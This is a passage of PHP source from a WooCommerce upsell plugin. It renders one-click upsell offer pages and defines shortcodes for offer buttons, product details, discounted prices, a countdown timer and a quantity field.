							    <p class="wps_wocuf_pro_product_desc">' . $product->get_description() . '</p></div>';

					$result .= '<div class="wps_wocuf_pro_product_price">
						    	<h4>' . $wps_wocuf_pro_before_offer_price_text . ' :
									 ' . $product->get_price_html() . '</h4></div></div></div>';

					$result .= '<div class="wps_wocuf_pro_offered_product_actions">
				    			<form class="wps_wocuf_pro_offer_form" method="post">
								<input type="hidden" name="ocuf_ns" value="' . esc_attr( $wp_nonce ) . '">
								<input type="hidden" name="ocuf_fid" value="' . esc_attr( $funnel_id ) . '">
								<input type="hidden" class="wps_wocuf_pro_variation_id" name="product_id" value="' . absint( $product->get_id() ) . '">
								<div id="wps_wocuf_pro_variation_attributes" ></div>
								<input type="hidden" name="ocuf_ofd" value="' . esc_attr( $offer_id ) . '">
								<input type="hidden" name="ocuf_ok" value="' . esc_attr( $order_key ) . '">
								<input type="hidden" name="wps_wocuf_post_nonce" value="' . wp_create_nonce( 'wps_wocuf_field_post_nonce' ) . '">
								<input type="hidden" name="wps_wocuf_after_post_nonce" value="' . wp_create_nonce( 'wps_wocuf_after_field_post_nonce' ) . '">
								<button data-id="' . esc_attr( $funnel_id ) . '" style="background-color:' . $wps_wocuf_pro_buy_button_color . '" class="wps_wocuf_pro_buy wps_wocuf_pro_custom_buy" type="submit" name="wps_wocuf_pro_buy">' . $wps_wocuf_pro_buy_text . '</button></form>
								<a style="color:' . $ocuf_th_button_color . '" 
								class="wps_wocuf_pro_skip wps_wocuf_pro_no" 
								href="?ocuf_ns=' . esc_attr( $wp_nonce ) . '
								&ocuf_th=1&ocuf_ok=' . esc_attr( $order_key ) . '
								&ocuf_ofd=' . esc_attr( $offer_id ) . '
								&ocuf_fid=' . esc_attr( $funnel_id ) . '">
								' . $wps_wocuf_pro_no_text . '</a>
								</div>
				    		</div></div>';

					$result .= '</div>';

					$result .= '</div></div></div>';
				} else {
					$error_msg = esc_html__( 'You ran out of the special offers session.', 'upsell-order-bump-offer-for-woocommerce' );

					$link_text = esc_html__( 'Go to the "Order details" page.', 'upsell-order-bump-offer-for-woocommerce' );

					$error_msg = apply_filters( 'wps_wocuf_pro_error_message', $error_msg );

					$link_text = apply_filters( 'wps_wocuf_pro_order_details_link_text', $link_text );

					$order_received_url = wc_get_endpoint_url( 'order-received', $order_id, wc_get_page_permalink( 'checkout' ) );

					$order_received_url = add_query_arg( 'key', rawurlencode( $order_key ), $order_received_url );

					$result .= esc_html( $error_msg ) . '<a href="' . esc_url( $order_received_url ) . '" class="button">' . esc_html( $link_text ) . '</a>';
				}
			} else {
				$error_msg = esc_html__( 'You ran out of the special offers session.', 'upsell-order-bump-offer-for-woocommerce' );

				$link_text = esc_html__( 'Go to the "Order details" page.', 'upsell-order-bump-offer-for-woocommerce' );

				$error_msg = apply_filters( 'wps_wocuf_pro_error_message', $error_msg );

				$link_text = apply_filters( 'wps_wocuf_pro_order_details_link_text', $link_text );

				$order_received_url = wc_get_endpoint_url( 'order-received', $order_id, wc_get_page_permalink( 'checkout' ) );

				$order_received_url = add_query_arg( 'key', rawurlencode( $order_key ), $order_received_url );

				$result .= esc_html( $error_msg ) . '<a href="' . esc_url( $order_received_url ) . '" class="button">' . esc_html( $link_text ) . '</a>';
			}
		}

		if ( ! isset( $_GET['ocuf_ok'] ) || ! isset( $_GET['ocuf_ofd'] ) || ! isset( $_GET['ocuf_fid'] ) ) {
			$wps_wocuf_pro_no_offer_text = get_option( 'wps_wocuf_pro_no_offer_text', esc_html__( 'Sorry, you have no offers', 'upsell-order-bump-offer-for-woocommerce' ) );

			$result .= '<div class="wps-wocuf_pro-no-offer"><h2>' . trim( $wps_wocuf_pro_no_offer_text, '"' ) . '</h2>';

			$result .= '<a class="button wc-backward" href="' . esc_url( apply_filters( 'woocommerce_return_to_shop_redirect', wc_get_page_permalink( 'shop' ) ) ) . '">' . esc_html__( 'Return to Shop', 'upsell-order-bump-offer-for-woocommerce' ) . '</a></div>';
		}

		return $result;
	}



	/**
	 * Applying offer discount on product price.
	 *
	 * @since    3.0.0
	 * @param    object $temp_product    Object of product.
	 * @param    string $price           Offer price.
	 * @return   object     $temp_product    Object of product with new offer price.
	 */
	public function wps_wocuf_pro_change_offered_product_price( $temp_product, $price ) {

		if ( ! empty( $price ) && ! empty( $temp_product ) ) {

			$payable_price = $temp_product->get_price();
			$sale_price    = $temp_product->get_sale_price();
			$regular_price = $temp_product->get_regular_price();
			$is_fixed      = false;

			// Change amount in case of chargeable currency is different.
			if ( ! empty( WC()->session ) && WC()->session->__isset( 's_selected_currency' ) && function_exists( 'wps_wmcs_fixed_price_for_simple_sales_price' ) ) {
				$_regular_price = wps_wmcs_fixed_price_for_simple_regular_price( $temp_product->get_id() );
				$_sale_price    = wps_wmcs_fixed_price_for_simple_sales_price( $temp_product->get_id() );

				$sale_price    = ! empty( $_sale_price ) ? $_sale_price : $sale_price;
				$regular_price = ! empty( $_regular_price ) ? $_regular_price : $regular_price;
				$payable_price = ! empty( $sale_price ) ? $sale_price : $regular_price;
				if ( ! empty( $_regular_price ) || ! empty( $_sale_price ) ) {
					$is_fixed = true;
				}
			}

			// Discount is in %.
			if ( false !== strpos( $price, '%' ) ) {

				$discounted_percent = trim( $price, '%' );
				$discounted_price   = floatval( $payable_price ) * ( floatval( $discounted_percent ) / 100 );

				// Original price must be greater than zero.
				if ( $payable_price > 0 ) {

					$offer_price = $payable_price - $discounted_price;
				} else {

					$offer_price = $payable_price;
				}
			} else { // Discount is fixed.

				$offer_price = floatval( $price );
			}

			/**
			 * Original price : $payable_price.
			 * Sale price : $sale_price.
			 * Regular price : $regular_price.
			 * Offer price : $offer_price.
			 */
			$wps_upsell_global_settings = get_option( 'wps_upsell_lite_global_options', array() );

			$price_html_format = ! empty( $wps_upsell_global_settings['offer_price_html_type'] ) ? $wps_upsell_global_settings['offer_price_html_type'] : 'regular';

			// ̶S̶a̶l̶e̶ ̶P̶r̶i̶c̶e̶  Offer Price.
			if ( 'sale' === $price_html_format ) {

				if ( ! empty( $sale_price ) ) {

					$temp_product->set_regular_price( $sale_price );
					$temp_product->set_sale_price( $offer_price );
				} else {

					// No sale price is present.
					$temp_product->set_sale_price( $offer_price );
				}
			} else { // ̶R̶e̶g̶u̶l̶a̶r̶ ̶P̶r̶i̶c̶e̶ Offer Price.

				// In this case set the regular price as sale.
				$temp_product->set_sale_price( $offer_price );
			}

			// Change amount in case of chargeable currency is different.
			if ( false === $is_fixed && ! empty( WC()->session ) && WC()->session->__isset( 's_selected_currency' ) && class_exists( 'Mwb_Multi_Currency_Switcher_For_Woocommerce_Public' ) ) {
				$currency_switcher_obj = new Mwb_Multi_Currency_Switcher_For_Woocommerce_Public( 'WPS Multi Currency Switcher For WooCommerce', '1.2.0' );
				$offer_price           = $currency_switcher_obj->wps_mmcsfw_get_price_of_product( $offer_price, $temp_product->get_id() );
			}

			$temp_product->set_price( $offer_price );
		} else {
			/**
			 * If the discount is 0 and fixed.
			 */
			$temp_product->set_price( 0 );
		}

		return $temp_product;
	}


	/**
	 * Shortcode for offer - Buy now button.
	 * Returns : Link :)
	 *
	 * Also Requires the ID to be applied on the link or button, for variable products only.
	 * Using this ID form is submitted from js.
	 *
	 * @since       3.0.0
	 */
	public function buy_now_shortcode_content() {
		$validate_shortcode = $this->validate_shortcode();

		if ( $validate_shortcode ) {

			$product_id = $this->get_upsell_product_id_for_shortcode();

			if ( ! empty( $product_id ) ) {

				$post_type = get_post_type( $product_id );

				if ( 'product' !== $post_type && 'product_variation' !== $post_type ) {

					return '';
				}

				if ( 'live_offer' === $validate_shortcode ) {

					$upsell_product = wc_get_product( $product_id );

					if ( $upsell_product->is_type( 'variable' ) ) {

						// In this case buy now form ( in variation selector shortcode ) will be posted from js.
						$buy_now_link = '#wps_upsell';
					} else {

						$wp_nonce  = isset( $_GET['ocuf_ns'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_ns'] ) ) : '';
						$order_key = isset( $_GET['ocuf_ok'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_ok'] ) ) : '';
						$offer_id  = isset( $_GET['ocuf_ofd'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_ofd'] ) ) : '';
						$funnel_id = isset( $_GET['ocuf_fid'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_fid'] ) ) : '';

						$buy_now_link = '?wps_wocuf_pro_buy
						=true&ocuf_ns=' . esc_attr( $wp_nonce ) . '
						&ocuf_ok=' . esc_attr( $order_key ) . '
						&ocuf_ofd=' . esc_attr( $offer_id ) . '
						&ocuf_fid=' . esc_attr( $funnel_id ) . '
						&product_id=' . absint( $product_id );
					}
				} elseif ( 'admin_view' === $validate_shortcode ) {

					$buy_now_link = '#preview';
				}

				return $buy_now_link;
			}
		}
	}


	/**
	 * Get upsell product id from offer page id.
	 *
	 * @since    3.0.0
	 */
	public function get_upsell_product_id_for_shortcode() {
		// Firstly try to get product id from url offer and funnel id i.e. the case of live offer.

		$product_id_from_get = wps_upsell_lite_get_pid_from_url_params_funnel_builder();

		// When it is live offer.
		if ( 'true' === $product_id_from_get['status'] ) {

			$funnel_id = $product_id_from_get['funnel_id'];
			$offer_id  = $product_id_from_get['offer_id'];

			// Get all funnels.
			$all_funnels = get_option( 'wps_wocuf_funnels_list', array() );

			$product_id = ! empty( $all_funnels[ $funnel_id ]['wps_wocuf_products_in_offer'][ $offer_id ] ) ? $all_funnels[ $funnel_id ]['wps_wocuf_products_in_offer'][ $offer_id ] : '';

			return $product_id;
		}

		// Will only execute from here when it is not live offer.

		// Get product id from current offer page post id.
		global $post;
		$offer_page_id = $post->ID;

		// Means this is Upsell offer template.
		$funnel_data = get_post_meta( $offer_page_id, 'wps_upsell_funnel_data', true );

		$product_found_in_funnel = false;

		if ( ! empty( $funnel_data ) && is_array( $funnel_data ) && count( $funnel_data ) ) {

			$funnel_id = $funnel_data['funnel_id'];
			$offer_id  = $funnel_data['offer_id'];

			// Get all funnels.
			$all_funnels = get_option( 'wps_wocuf_funnels_list', array() );

			$product_id = ! empty( $all_funnels[ $funnel_id ]['wps_wocuf_products_in_offer'][ $offer_id ] ) ? $all_funnels[ $funnel_id ]['wps_wocuf_products_in_offer'][ $offer_id ] : '';

			if ( ! empty( $product_id ) ) {

				$product_found_in_funnel = true;
				return $product_id;
			}
		}

		// Get global product only for Custom Offer page and not for Upsell offer templates.
		if ( empty( $funnel_data ) && ! $product_found_in_funnel ) {

			$wps_upsell_global_settings = get_option( 'wps_upsell_lite_global_options', array() );

			$product_id = ! empty( $wps_upsell_global_settings['global_product_id'] ) ? $wps_upsell_global_settings['global_product_id'] : '';

			if ( ! empty( $product_id ) ) {

				return $product_id;
			}
		}

		/**
		 * Product not selected? show alert! Will run one time in one reload.
		 * Run this alert only on a page.
		 */
		if ( is_page() && false === wp_cache_get( 'wps_upsell_no_product_in_offer' ) ) {

			$product_not_selected_alert = esc_html__( 'One Click Upsell', 'upsell-order-bump-offer-for-woocommerce' );

			// For Upsell offer template.
			if ( ! empty( $funnel_data ) ) {

				$product_not_selected_content = esc_html__( 'Offer Product is not selected, please save a Offer Product in Funnel Offer settings.', 'upsell-order-bump-offer-for-woocommerce' );
			} else {

				// For Custom offer page.
				$product_not_selected_content = esc_html__( 'Custom Offer page - detected! Please save a global Offer product in Global settings for testing purpose.', 'upsell-order-bump-offer-for-woocommerce' );
			}

			?>

			<script type="text/javascript">
				var product_not_selected_alert = '<?php echo esc_html( $product_not_selected_alert ); ?>';

				var product_not_selected_content = '<?php echo esc_html( $product_not_selected_content ); ?> ';

				swal(product_not_selected_alert, product_not_selected_content, 'warning');
			</script>

			<?php
		}

		wp_cache_set( 'wps_upsell_no_product_in_offer', 'true' );
	}



	/**
	 * Shortcode for offer - No thanks button.
	 * Returns : Link :)
	 *
	 * @since       3.0.0
	 */
	public function no_thanks_shortcode_content() {
		$validate_shortcode = $this->validate_shortcode();

		if ( $validate_shortcode ) {

			$product_id = $this->get_upsell_product_id_for_shortcode();

			if ( ! empty( $product_id ) ) {

				$post_type = get_post_type( $product_id );

				if ( 'product' !== $post_type && 'product_variation' !== $post_type ) {

					return '';
				}

				if ( 'live_offer' === $validate_shortcode ) {

					$wp_nonce  = isset( $_GET['ocuf_ns'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_ns'] ) ) : '';
					$order_key = isset( $_GET['ocuf_ok'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_ok'] ) ) : '';
					$offer_id  = isset( $_GET['ocuf_ofd'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_ofd'] ) ) : '';
					$funnel_id = isset( $_GET['ocuf_fid'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_fid'] ) ) : '';

					$no_thanks_link = '?ocuf_ns=' . esc_attr( $wp_nonce ) . '
					&ocuf_th=1&ocuf_ok=' . esc_attr( $order_key ) . '
					&ocuf_ofd=' . esc_attr( $offer_id ) . '
					&ocuf_fid=' . esc_attr( $funnel_id );
				} elseif ( 'admin_view' === $validate_shortcode ) {

					$no_thanks_link = '#preview';
				}

				return $no_thanks_link;
			}
		}
	}



	/**
	 * Shortcode for Upsell product title.
	 * Returns : Just the Content :)
	 *
	 * @since       3.0.0
	 */
	public function product_title_shortcode_content() {
		$validate_shortcode = $this->validate_shortcode();

		if ( $validate_shortcode ) {

			$product_id = $this->get_upsell_product_id_for_shortcode();

			if ( ! empty( $product_id ) ) {

				$post_type = get_post_type( $product_id );

				if ( 'product' !== $post_type && 'product_variation' !== $post_type ) {

					return '';
				}

				$upsell_product = wc_get_product( $product_id );

				$upsell_product_title = $upsell_product->get_title();
				$upsell_product_title = ! empty( $upsell_product_title ) ? $upsell_product_title : '';

				return $upsell_product_title;
			}
		}
	}


	/**
	 * Shortcode for Upsell product description.
	 * Returns : Just the Content :)
	 *
	 * @since       3.0.0
	 */
	public function product_description_shortcode_content() {
		$validate_shortcode = $this->validate_shortcode();

		if ( $validate_shortcode ) {

			$product_id = $this->get_upsell_product_id_for_shortcode();

			if ( ! empty( $product_id ) ) {

				$post_type = get_post_type( $product_id );

				if ( 'product' !== $post_type && 'product_variation' !== $post_type ) {

					return '';
				}

				$upsell_product = wc_get_product( $product_id );

				$upsell_product_desc = $upsell_product->get_description();
				$upsell_product_desc = ! empty( $upsell_product_desc ) ? $upsell_product_desc : '';

				return $upsell_product_desc;
			}
		}
	}


	/**
	 * Shortcode for Upsell product short description.
	 * Returns : Just the Content :)
	 *
	 * @since       3.0.0
	 */
	public function product_short_description_shortcode_content() {
		$validate_shortcode = $this->validate_shortcode();

		if ( $validate_shortcode ) {

			$product_id = $this->get_upsell_product_id_for_shortcode();

			if ( ! empty( $product_id ) ) {

				$post_type = get_post_type( $product_id );

				if ( 'product' !== $post_type && 'product_variation' !== $post_type ) {

					return '';
				}

				$upsell_product = wc_get_product( $product_id );

				$upsell_product_short_desc = $upsell_product->get_short_description();
				$upsell_product_short_desc = ! empty( $upsell_product_short_desc ) ? $upsell_product_short_desc : '';

				return $upsell_product_short_desc;
			}
		}
	}


	/**
	 * Shortcode for Upsell product image.
	 *
	 * @param mixed $atts shortcode attributes.
	 * @since       3.0.0
	 */
	public function product_image_shortcode_content( $atts ) {

		$validate_shortcode = $this->validate_shortcode();
		if ( $validate_shortcode ) {

			$live_params_from_url = wps_upsell_lite_get_pid_from_url_params_funnel_builder();

			// When Live Offer.
			if ( ! empty( $live_params_from_url['status'] ) && 'true' === $live_params_from_url['status'] ) {

				$offer_id  = ! empty( $live_params_from_url['offer_id'] ) ? wc_clean( $live_params_from_url['offer_id'] ) : '';
				$funnel_id = ! empty( $live_params_from_url['funnel_id'] ) ? wc_clean( $live_params_from_url['funnel_id'] ) : '';

				if ( ! empty( $funnel_id ) && ! empty( $offer_id ) ) {

					$all_funnels = get_option( 'wps_wocuf_funnels_list', array() );

					$upsell_product_image_post_id = ! empty( $all_funnels[ $funnel_id ]['wps_upsell_offer_image'][ $offer_id ] ) ? $all_funnels[ $funnel_id ]['wps_upsell_offer_image'][ $offer_id ] : '';

					if ( ! empty( $upsell_product_image_post_id ) ) {

						$image_attributes = wp_get_attachment_image_src( $upsell_product_image_post_id, 'full' );

						$upsell_product_image_src = ! empty( $image_attributes[0] ) && filter_var( $image_attributes[0], FILTER_VALIDATE_URL ) ? $image_attributes[0] : false;
					}

					if ( ! empty( $upsell_product_image_src ) ) {

						// Shortcode attributes.
						$atts = shortcode_atts(
							array(
								'id'    => '',
								'class' => '',
								'style' => '',
							),
							$atts
						);

						$id    = $atts['id'];
						$class = $atts['class'];
						$style = $atts['style'];

						$upsell_product_image_src_div =
							'<div id="' . esc_attr( $id ) . '" class="wps_upsell_offer_product_image ' . esc_attr( $class ) . '" style="' . esc_attr( $style ) . '">
								<img src="' . esc_url( $upsell_product_image_src ) . '">
							</div>';

						return $upsell_product_image_src_div;
					}
				}
			} else { // When not Live Offer.

				global $post;
				$offer_page_id = $post->ID;

				// Means this is Upsell offer template.
				$funnel_data = get_post_meta( $offer_page_id, 'wps_upsell_funnel_data', true );

				if ( ! empty( $funnel_data ) && is_array( $funnel_data ) ) {

					$funnel_id = $funnel_data['funnel_id'];
					$offer_id  = $funnel_data['offer_id'];

					if ( ! empty( $funnel_id ) && ! empty( $offer_id ) ) {

						$all_funnels = get_option( 'wps_wocuf_funnels_list', array() );

						$upsell_product_image_post_id = ! empty( $all_funnels[ $funnel_id ]['wps_upsell_offer_image'][ $offer_id ] ) ? $all_funnels[ $funnel_id ]['wps_upsell_offer_image'][ $offer_id ] : '';

						if ( ! empty( $upsell_product_image_post_id ) ) {

							$image_attributes = wp_get_attachment_image_src( $upsell_product_image_post_id, 'full' );

							$upsell_product_image_src = ! empty( $image_attributes[0] ) && filter_var( $image_attributes[0], FILTER_VALIDATE_URL ) ? $image_attributes[0] : false;
						}

						if ( ! empty( $upsell_product_image_src ) ) {

							// Shortcode attributes.
							$atts = shortcode_atts(
								array(
									'id'    => '',
									'class' => '',
									'style' => '',
								),
								$atts
							);

							$id    = $atts['id'];
							$class = $atts['class'];
							$style = $atts['style'];

							$upsell_product_image_src_div =
								'<div id="' . esc_attr( $id ) . '" class="wps_upsell_offer_product_image ' . esc_attr( $class ) . '" style="' . esc_attr( $style ) . '">
									<img src="' . esc_url( $upsell_product_image_src ) . '">
								</div>';

							return $upsell_product_image_src_div;
						}
					}
				}
			}

			$product_id = $this->get_upsell_product_id_for_shortcode();

			if ( ! empty( $product_id ) ) {

				$post_type = get_post_type( $product_id );

				if ( 'product' !== $post_type && 'product_variation' !== $post_type ) {

					return '';
				}

				$upsell_product_image = wp_get_attachment_image_src( get_post_thumbnail_id( $product_id ), 'full' );

				$upsell_product_image_src = ! empty( $upsell_product_image[0] ) ? $upsell_product_image[0] : wc_placeholder_img_src();

				// Shortcode attributes.
				$atts = shortcode_atts(
					array(
						'id'    => '',
						'class' => '',
						'style' => '',
					),
					$atts
				);

				$id    = $atts['id'];
				$class = $atts['class'];
				$style = $atts['style'];

				$upsell_product_image_src_div =
					'<div id="' . esc_attr( $id ) . '" class="wps_upsell_offer_product_image ' . esc_attr( $class ) . '" style="' . esc_attr( $style ) . '">
						<img src="' . esc_url( $upsell_product_image_src ) . '">
					</div>';
				return $upsell_product_image_src_div;
			}
		}
	}


	/**
	 * Shortcode for Upsell product price.
	 *
	 * @param mixed $atts shortcode attributes.
	 * @since       3.0.0
	 */
	public function product_price_shortcode_content( $atts ) {

		$validate_shortcode = $this->validate_shortcode();

		if ( $validate_shortcode ) {

			$product_id = $this->get_upsell_product_id_for_shortcode();

			if ( ! empty( $product_id ) ) {

				$post_type = get_post_type( $product_id );

				if ( 'product' !== $post_type && 'product_variation' !== $post_type ) {
					return '';
				}

				$upsell_product = wc_get_product( $product_id );

				// Get offer discount.
				$upsell_offered_discount = wps_upsell_lite_get_product_discount_funnel_builder();

				// Apply discount on product.
				if ( ! empty( $upsell_offered_discount ) ) {

					$upsell_product = $this->wps_wocuf_pro_change_offered_product_price( $upsell_product, $upsell_offered_discount );
				} else {
					$upsell_product->set_price( 0 );
				}

				$upsell_product_price_html = $upsell_product->get_price_html();
				$upsell_product_price_html = ! empty( $upsell_product_price_html ) ? $upsell_product_price_html : '';

				/**
				 * Replaces the currency switcher fixed price.
				 */
				if ( ! empty( WC()->session ) && WC()->session->__isset( 's_selected_currency' ) ) {

					if ( function_exists( 'wps_wmcs_fixed_price_for_simple_sales_price' ) ) {
						$_regular_price = wps_wmcs_fixed_price_for_simple_regular_price( $upsell_product->get_id() );
						$_sale_price    = wps_wmcs_fixed_price_for_simple_sales_price( $upsell_product->get_id() );
					} else {
						$_regular_price = $upsell_product->get_regular_price();
						$_sale_price    = $upsell_product->get_price();
					}

					if ( empty( $upsell_offered_discount ) ) {
						$_sale_price = 'full_disc';
					}

					// In case of fixed custom price in currency switcher.
					if ( ! empty( $_regular_price ) || ! empty( $_sale_price ) ) {
						/**
						 * Upsell offer will be zero then the offer price will not be changed.
						 * In that case add sale price as the payable price.
						 */
						if ( empty( $upsell_offered_discount ) ) {
							if ( ! empty( $_sale_price ) && 'full_disc' !== $_sale_price ) {
								$upsell_product_price_html = wc_format_sale_price( $_regular_price, $_sale_price );
							} elseif ( 'full_disc' === $_sale_price ) {
								$upsell_product_price_html = wc_format_sale_price( $_regular_price, 0 );
							} else {
								$upsell_product_price_html = wc_price( $_regular_price );
							}
						} else {
							$upsell_product_price_html = wc_format_sale_price( $_regular_price, $upsell_product->get_price() );
						}
					}
				}

				// Remove amount class, as it changes price css wrt theme change.
				$upsell_product_price_html = str_replace( ' amount', ' wps-upsell-amount', $upsell_product_price_html );

				// Shortcode attributes.
				$atts = shortcode_atts(
					array(
						'id'    => '',
						'class' => '',
						'style' => '',
					),
					$atts
				);

				$id    = esc_attr( $atts['id'] );
				$class = esc_attr( $atts['class'] );
				$style = esc_attr( $atts['style'] );

				$upsell_product_price_html_div = "<div id='$id' class='wps_upsell_offer_product_price $class' style='$style'>
						$upsell_product_price_html</div>";

				/**
				 * Replaces the currrency symbol.
				 */
				if ( ! empty( WC()->session ) && WC()->session->__isset( 's_selected_currency' ) ) {

					$selected_currency = WC()->session->get( 's_selected_currency' );
					$store_currency    = get_woocommerce_currency();

					if ( $selected_currency !== $store_currency ) {
						$store_currency_symbol    = get_option( 'wps_mmcsfw_symbol_' . $store_currency );
						$selected_currency_symbol = get_option( 'wps_mmcsfw_symbol_' . $selected_currency );

						// Remove default currency into selected currency.
						$upsell_product_price_html_div = str_replace( $store_currency_symbol, $selected_currency_symbol, $upsell_product_price_html_div );
					}
				}

				return $upsell_product_price_html_div;
			}
		}
	}


	/**
	 * Shortcode for Upsell product shipping price.
	 *
	 * @param mixed $atts shortcode attributes.
	 * @since       3.0.0
	 */
	public function upsell_product_shipping_price_shortcode_content( $atts ) {

		$validate_shortcode = $this->validate_shortcode();

		if ( $validate_shortcode ) {

			$product_id = $this->get_upsell_product_id_for_shortcode();
			$atts       = shortcode_atts(
				array(
					'id'    => '',
					'class' => '',
					'style' => '',
				),
				$atts
			);

			// Sanitize and escape user-provided attributes.
			$id    = esc_attr( $atts['id'] );
			$class = esc_attr( $atts['class'] );
			$style = esc_attr( $atts['style'] );

			$upsell_shipping_product = wps_wocfo_hpos_get_meta_data_funnel_builder( $product_id, 'wps_upsell_simple_shipping_product_' . $product_id, true );

			$upsell_product_price_html_div = "Shipping Price <br> <div id='$id' class='wps_upsell_offer_product_price $class' style='$style'>
                    " . wc_price( $upsell_shipping_product ) . '</div>';
		}

		return $upsell_product_price_html_div;
	}

	/**
	 * Shortcode for offer - product variations.
	 *
	 * @since       3.0.0
	 */
	public function variations_selector_shortcode_content() {
		return '';
	}


	/**
	 * Shortcode for Default Gutenberg offer identification.
	 * Returns : empty string.
	 *
	 * @since       3.0.0
	 */
	public function default_offer_identification() {
		return '';
	}


	/**
	 * Shortcode for star review.
	 * Returns : star review html.
	 *
	 * @param mixed $atts shrtcode attributes.
	 * @since       3.0.0
	 */
	public function product_star_review( $atts ) {

		$stars = ! empty( $atts['stars'] ) ? abs( (float) $atts['stars'] ) : '5';

		$stars = ( $stars >= 1 && $stars <= 5 ) ? $stars : '5';

		$stars_percent = $stars * 20;

		$review_html = '<div class="wps-upsell-star-rating"><span style="width: ' . esc_attr( $stars_percent ) . '%;"></div>';

		return $review_html;
	}


	/**
	 * Shortcode for offer - Timer button.
	 *
	 * @param array  $atts    atts.
	 * @param string $content content.
	 *
	 * @since       3.0.0
	 */
	public function timer_shortcode_content( $atts, $content = '' ) {

		$validate_shortcode = $this->validate_shortcode();

		if ( $validate_shortcode ) {

			$minutes    = ! empty( $atts['minutes'] ) && is_numeric( $atts['minutes'] ) ? abs( (float) $atts['minutes'] ) : 5;
			$expiration = $minutes * 60;

			if ( empty( $expiration ) || ! is_numeric( $expiration ) ) {

				return esc_html__( 'Time is not specified correctly.', 'upsell-order-bump-offer-for-woocommerce' );
			}

			?>

			<?php ob_start(); ?>

			<?php if ( false === wp_cache_get( 'wps_upsell_countdown_timer' ) ) : ?>

				<script type="text/javascript">
					jQuery(document).ready(function($) {

						// Set the date we're counting down to.
						var current = new Date();
						var expiration = parseFloat(<?php echo wp_json_encode( (float) $expiration ); ?>); // Digit in seconds.
						<?php
						?>
						var offer_id = <?php echo ! empty( $_GET['ocuf_ofd'] ) ? wp_json_encode( absint( wp_unslash( $_GET['ocuf_ofd'] ) ) ) : 'null'; ?>;

						var timer_limit = sessionStorage.getItem('timerlimit_' + offer_id);
						var countDowntime = null != offer_id && null != timer_limit ? timer_limit : current.setSeconds(current.getSeconds() + expiration);

						// Update the count down every 1 second.
						var timer = setInterval(function() {

							// Find the distance between now and the count down time.
							var distance = countDowntime - new Date().getTime();

							// Time calculations for days, hours, minutes and seconds
							var hours = Math.floor((distance % (1000 * 60 * 60 * 24)) / (1000 * 60 * 60));
							var minutes = Math.floor((distance % (1000 * 60 * 60)) / (1000 * 60));
							var seconds = Math.floor((distance % (1000 * 60)) / 1000);

							// If the count down is finished, redirect;
							if (distance < 0) {

								clearInterval(timer);

								// Expired the session before redirecting.
								$('a').each(function() {

									if (this.href.includes('ocuf_th')) {

										jQuery(this)[0].click();
									}
								});

							} else {

								if (seconds.toString().length == '1') {

									seconds = '0' + seconds;

								}

								if (minutes.toString().length == '1') {

									minutes = '0' + minutes;

								}

								$('.wps_upsell_lite_display_hours').html(hours);
								$('.wps_upsell_lite_display_minutes').html(minutes);
								$('.wps_upsell_lite_display_seconds').html(seconds);

							}

						}, 300);

						sessionStorage.setItem('timerlimit_' + offer_id, countDowntime);
					});
				</script>

				<?php wp_cache_set( 'wps_upsell_countdown_timer', 'true' ); ?>

			<?php endif; ?>

			<!-- Countdown timer html. -->
			<span class="wps_upsell_lite_display_timer_wrap">
				<span class="wps_upsell_lite_timer_digit">
					<span class="wps_upsell_lite_display_minutes wps_upsell_lite_display_timer">00</span>
					<span class="wps_upsell_lite_text"><?php esc_html_e( 'minutes', 'upsell-order-bump-offer-for-woocommerce' ); ?></span>
				</span>
				<span class="wps_upsell_lite_timer_digit">
					<span class="wps_upsell_lite_display_timer_col">:</span>
				</span>
				<span class="wps_upsell_lite_timer_digit">
					<span class="wps_upsell_lite_display_seconds wps_upsell_lite_display_timer">00</span>
					<span class="wps_upsell_lite_text"><?php esc_html_e( 'seconds', 'upsell-order-bump-offer-for-woocommerce' ); ?></span>
				</span>
			</span>

			<?php

			$output = ob_get_contents();
			ob_end_clean();

			return $output;
		}
	}


	/**
	 * Shortcode for quantity.
	 * Returns : html :)
	 *
	 * Shows woocommerce quantity field.
	 *
	 * @param mixed $atts shortcode attributes.
	 * @since       3.0.0
	 */
	public function quantity_shortcode_content( $atts ) {

		$validate_shortcode = $this->validate_shortcode();

		if ( $validate_shortcode ) {

			$maximum = ! empty( $atts['max'] ) ? absint( $atts['max'] ) : 3;
			$minimum = ! empty( $atts['min'] ) ? absint( $atts['min'] ) : 1;

			$product_id = $this->get_upsell_product_id_for_shortcode();

			if ( ! empty( $product_id ) ) {

				$post_type = get_post_type( $product_id );
				$product   = wc_get_product( $product_id );

				if ( empty( $product ) ) {

					return '';
				}

				if ( 'product' !== $post_type && 'product_variation' !== $post_type ) {

					return '';
				}

				ob_start();

				?>

				<!-- Countdown timer html. -->
				<div class="wps_upsell_quantity quantity">
					<label class="screen-reader-text" for="wps_upsell_quantity_field"><?php echo esc_html( $product->get_title() ); ?></label>
					<input type="number" id="wps_upsell_quantity_field" class="input-text qty text wps_upsell_quantity_input" step="1" min="<?php echo ( esc_html( $minimum ) ); ?>" max="<?php echo ( esc_html( $maximum ) ); ?>" value="1" title="Qty" inputmode="numeric">
				</div>

				<?php

				$output = ob_get_contents();
				ob_end_clean();

				return $output;
			}
		}
	}

	/**
	 * Remove Currency switcher on upsell page.
	 *
	 * @param mixed $content content.
	 * @since 3.6.3
	 */
	public function hide_switcher_on_upsell_page( $content = '' ) {

		$validate_shortcode = $this->validate_shortcode();
		if ( 'live_offer' === $validate_shortcode ) {
			return '';
		} else {
			return $content;
		}
	}


	/**
	 * Remove http and https from Upsell Action shortcodes added by Page Builders.
	 *
	 * @param string $content content.
	 *
	 * @since    2.0.3
	 */
	public function filter_upsell_shortcodes_content( $content = '' ) {

		$upsell_yes_shortcode = array( 'http://?wps_wocuf_pro_buy', 'https://?wps_wocuf_pro_buy' );
		$upsell_no_shortcode  = array( 'http://?ocuf_ns', 'https://?ocuf_ns' );

		$content = str_replace( $upsell_yes_shortcode, '?wps_wocuf_pro_buy', $content );
		$content = str_replace( $upsell_no_shortcode, '?ocuf_ns', $content );

		$upsell_yes_shortcode = array( 'http://[wps_upsell_yes]', 'https://[wps_upsell_yes]' );
